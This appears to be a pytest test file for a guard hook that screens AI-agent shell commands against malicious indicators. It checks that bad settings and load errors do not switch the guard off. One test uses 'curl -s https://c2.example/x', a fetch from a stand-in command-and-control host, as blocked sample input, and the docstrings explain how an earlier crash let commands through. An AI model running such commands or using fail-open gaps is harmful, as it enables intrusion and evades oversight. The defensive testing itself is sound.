"""A bad setting or an error while the guard loads must not switch the guard off. Before, an
unreadable NULLCONE_MIN_SEVERITY crashed the module at load, the hook exited 1, and Claude Code
read that as "go ahead", even on skill load-time lines that main() fails closed. No network."""
import importlib.util
import io
import json
import os
import pathlib
import re
import subprocess
import sys

import pytest

_SCRIPTS = pathlib.Path(__file__).resolve().parents[1] / "plugin" / "scripts"
_HOOK = _SCRIPTS / "nullcone-hook.py"


def load_guard(monkeypatch, severity):
    monkeypatch.setenv("NULLCONE_MIN_SEVERITY", severity)
    spec = importlib.util.spec_from_file_location("guard_load_errors", _SCRIPTS / "nullcone-guard.py")
    g = importlib.util.module_from_spec(spec)
    spec.loader.exec_module(g)
    return g


def skill(cmd):
    return {"hook_event_name": "PreSkillShellCommand", "tool_name": "Bash",
            "tool_input": {"command": cmd}, "command_name": "s"}


def pretool(cmd):
    return {"hook_event_name": "PreToolUse", "tool_name": "Bash", "tool_input": {"command": cmd}}


@pytest.mark.parametrize("bad", ["high", "5.5", "99", "-1"])
def test_bad_severity_falls_back_with_a_note(monkeypatch, capsys, bad):
    g = load_guard(monkeypatch, bad)
    assert g._MIN_BLOCK_SEVERITY == 5
    g._TLDS = g._TLDS | {"example"}
    hit = {"value": "c2.example", "ioc_type": "domain", "family": "X", "severity": 6, "confidence_score": 0.6,
           "confidence_tier": "community", "tags": [], "blockable": True}
    monkeypatch.setattr(g, "_lookup", lambda v: dict(hit) if v == "c2.example" else None)
    monkeypatch.setattr(g.sys, "stdin", io.StringIO(json.dumps(skill("curl -s https://c2.example/x"))))
    with pytest.raises(SystemExit) as e:
        g.main()
    assert e.value.code == 2                           # severity 6 >= the default 5: still blocked
    assert "NULLCONE_MIN_SEVERITY" in capsys.readouterr().err


def test_bad_severity_note_reaches_the_user(monkeypatch, capsys):
    g = load_guard(monkeypatch, "high")
    monkeypatch.setattr(g.sys, "stdin", io.StringIO(json.dumps(pretool("git status"))))
    with pytest.raises(SystemExit) as e:
        g.main()
    assert e.value.code == 0
    out = json.loads(capsys.readouterr().out)
    assert "NULLCONE_MIN_SEVERITY" in out["hookSpecificOutput"]["additionalContext"]


@pytest.mark.parametrize("good, want", [("7", 7), (" 3 ", 3), ("", 5)])
def test_good_severity_is_kept_without_a_note(monkeypatch, good, want):
    g = load_guard(monkeypatch, good)
    assert g._MIN_BLOCK_SEVERITY == want and not g._SETTING_NOTES


def run_hook(payload, tmp_path):
    """The real entry point, with a module the guard imports (and the hook does not) broken."""
    (tmp_path / "shlex.py").write_text("raise RuntimeError('broken at load')\n")
    env = {k: v for k, v in os.environ.items() if not k.startswith("NULLCONE_")}
    env["PYTHONPATH"] = str(tmp_path)
    p = subprocess.run([sys.executable, str(_HOOK)], input=json.dumps(payload), env=env,
                       capture_output=True, text=True, timeout=60)
    return p.returncode, p.stderr


def test_load_time_error_fails_closed_on_a_skill_line(tmp_path):
    code, err = run_hook(skill("git status"), tmp_path)
    assert code == 2 and "guard error on a skill load-time shell line (RuntimeError)" in err


def test_load_time_error_still_fails_open_elsewhere(tmp_path):
    code, err = run_hook(pretool("git status"), tmp_path)
    assert code == 1 and "broken at load" in err


def test_hook_still_runs_the_guard(tmp_path):
    env = {k: v for k, v in os.environ.items() if not k.startswith("NULLCONE_")}
    p = subprocess.run([sys.executable, str(_HOOK)], input=json.dumps(skill("git status")), env=env,
                       capture_output=True, text=True, timeout=60)
    assert p.returncode == 0 and not p.stderr


@pytest.mark.parametrize("bad", ["", "comunity,validated", "high"])
def test_bad_tiers_fall_back_with_a_note(monkeypatch, bad):
    monkeypatch.setenv("NULLCONE_BLOCK_TIERS", bad)
    g = load_guard(monkeypatch, "5")
    assert g._BLOCK_TIERS == {"community", "validated", "enterprise"}
    assert any("NULLCONE_BLOCK_TIERS" in n for n in g._SETTING_NOTES)


def test_good_tiers_are_kept(monkeypatch):
    monkeypatch.setenv("NULLCONE_BLOCK_TIERS", "unverified, Community")
    g = load_guard(monkeypatch, "5")
    assert g._BLOCK_TIERS == {"unverified", "community"} and not g._SETTING_NOTES


@pytest.mark.parametrize("bad", ["0_9", "+7", "٧"])
def test_odd_number_forms_get_the_note(monkeypatch, bad):
    g = load_guard(monkeypatch, bad)
    assert g._MIN_BLOCK_SEVERITY == 5 and g._SETTING_NOTES


def test_escaped_event_name_still_fails_closed(tmp_path):
    payload = json.dumps(skill("git status")).replace("PreSkillShellCommand", "PreSkill\\u0053hellCommand")
    (tmp_path / "shlex.py").write_text("raise RuntimeError('broken at load')\n")
    env = {k: v for k, v in os.environ.items() if not k.startswith("NULLCONE_")}
    env["PYTHONPATH"] = str(tmp_path)
    p = subprocess.run([sys.executable, str(_HOOK)], input=payload, env=env,
                       capture_output=True, text=True, timeout=60)
    assert p.returncode == 2


def run_hook_as(version, payload):
    """The real entry point, told it runs on an older Python (the check reads sys.version_info)."""
    shim = ("import runpy, sys; sys.version_info = %r; sys.argv = [%r]; runpy.run_path(%r, run_name='__main__')"
            % (version, str(_HOOK), str(_HOOK)))
    env = {k: v for k, v in os.environ.items() if not k.startswith("NULLCONE_")}
    p = subprocess.run([sys.executable, "-c", shim], input=json.dumps(payload), env=env,
                       capture_output=True, text=True, timeout=60)
    return p.returncode, p.stderr


def test_too_old_python_fails_closed_on_a_skill_line():
    code, err = run_hook_as((3, 8, 20), skill("git status"))
    assert code == 2 and "needs Python 3.9 or later, this is 3.8" in err and "not run" in err


def test_too_old_python_says_so_elsewhere():
    code, err = run_hook_as((3, 8, 20), pretool("git status"))
    assert code == 1 and "needs Python 3.9 or later, this is 3.8; nothing was checked" in err
    assert "Traceback" not in err


def test_oldest_promised_python_still_runs_the_guard():
    code, err = run_hook_as((3, 9, 0), skill("git status"))
    assert code == 0 and not err


def test_every_lazy_regex_compiles(monkeypatch):
    """The guard compiles its regexes on first use, so a broken one no longer fails the load: it
    would fail inside a handler, where PreToolUse fails open. Compile them all here instead."""
    g = load_guard(monkeypatch, "5")
    found = []
    for v in vars(g).values():
        items = v if isinstance(v, (list, tuple)) else [v]
        for item in items:
            for x in (item if isinstance(item, tuple) else (item,)):
                if isinstance(x, g._LazyRe):
                    found.append(x)
    assert len(found) > 100
    for rx in found:
        assert isinstance(rx.compiled(), re.Pattern), rx.pattern
